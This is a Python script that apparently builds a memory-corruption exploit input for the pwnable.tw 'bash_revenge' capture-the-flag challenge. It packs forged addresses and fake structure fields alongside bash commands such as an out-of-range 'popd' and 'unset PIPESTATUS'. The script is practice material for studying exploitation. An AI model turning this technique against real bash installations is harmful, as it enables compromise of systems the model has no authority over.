import struct

LOCALBUF = 0x6b7c40
H_OFF = 0x40
B = LOCALBUF + H_OFF + 8
P_OFF = 0x38
M = (LOCALBUF + P_OFF)//8

def blk1():
    b = bytearray(b' ' * 128)
    s = ('popd +-%d;A=1;echo M1 >&2 #' % M).encode()
    b[0:len(s)] = s
    b[P_OFF:P_OFF+8] = struct.pack('<Q', B)
    b[H_OFF:H_OFF+8] = struct.pack('<Q', 0x30555503f7)
    b[0x78:0x7c] = struct.pack('<I', 0x30)
    b[0x7f] = 0x0a
    return bytes(b)

def blk2():
    b = bytearray(b' ' * 128)
    ct = b'echo "$PIPESTATUS" >&2 #'
    b[0:len(ct)] = ct
    b[0x20:0x2b] = b'PIPESTATUS\x00'
    b[0x48:0x50] = struct.pack('<Q', LOCALBUF + 0x20)
    b[0x50:0x58] = struct.pack('<Q', 0x6b2288)
    b[0x70:0x74] = struct.pack('<I', 0)
    b[0x7f] = 0x0a
    return bytes(b)

data = b'cd /; unset PIPESTATUS\n' + blk1() + blk2()
open('/home/folly/ctf/pwnable.tw/bash_revenge/work/input4.bin', 'wb').write(data)
print('written', len(data))
